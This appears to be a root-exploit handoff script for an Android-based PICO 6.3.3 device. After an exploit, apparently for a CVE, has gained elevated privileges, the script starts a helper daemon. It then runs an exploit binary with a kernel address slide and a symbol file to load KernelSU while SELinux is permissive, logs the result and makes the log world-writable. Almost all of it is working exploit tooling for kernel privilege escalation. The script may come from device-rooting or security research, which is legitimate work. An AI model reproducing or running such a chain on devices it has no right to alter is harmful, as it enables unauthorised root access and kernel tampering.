#!/system/bin/sh
# PICO 6.3.3 UAR root handoff: start pbd, then patch/load KernelSU while
# SELinux is still permissive in this process's inherited UAR context.
umask 0
DIR=/data/local/tmp/cve99491
PBD=$DIR/pbd
SOCK=@picobox-pbd
LOG=$DIR/uar_after_root.log
SLIDE=$(cat "$DIR/uar_slide.txt" 2>/dev/null)

{
    echo "== uar after_root =="
    date
    id
    grep -E '^(Uid|Gid|Cap)' /proc/self/status
    echo "enforce=$(cat /sys/fs/selinux/enforce 2>&1)"
    echo "slide=$SLIDE"
    echo "== start pbd =="
    "$PBD" stop "$SOCK" >/dev/null 2>&1
    "$PBD" serve "$SOCK"
    sleep 1
    "$PBD" ping "$SOCK"
    echo "== ksu-load =="
    cd "$DIR" || exit 1
    CVE99491_SLIDE="$SLIDE" CVE99491_SYMS="$DIR/ko-syms.txt" \
        CVE99491_WORKDIR="$DIR" ./exp ksu-load
    echo "ksu-load rc=$?"
    echo "== after ksu-load =="
    echo "enforce=$(cat /sys/fs/selinux/enforce 2>&1)"
    grep -i kernelsu /proc/modules
    ls -la /data/adb /data/adb/ksu/bin 2>&1
} > "$LOG" 2>&1
chmod 666 "$LOG"
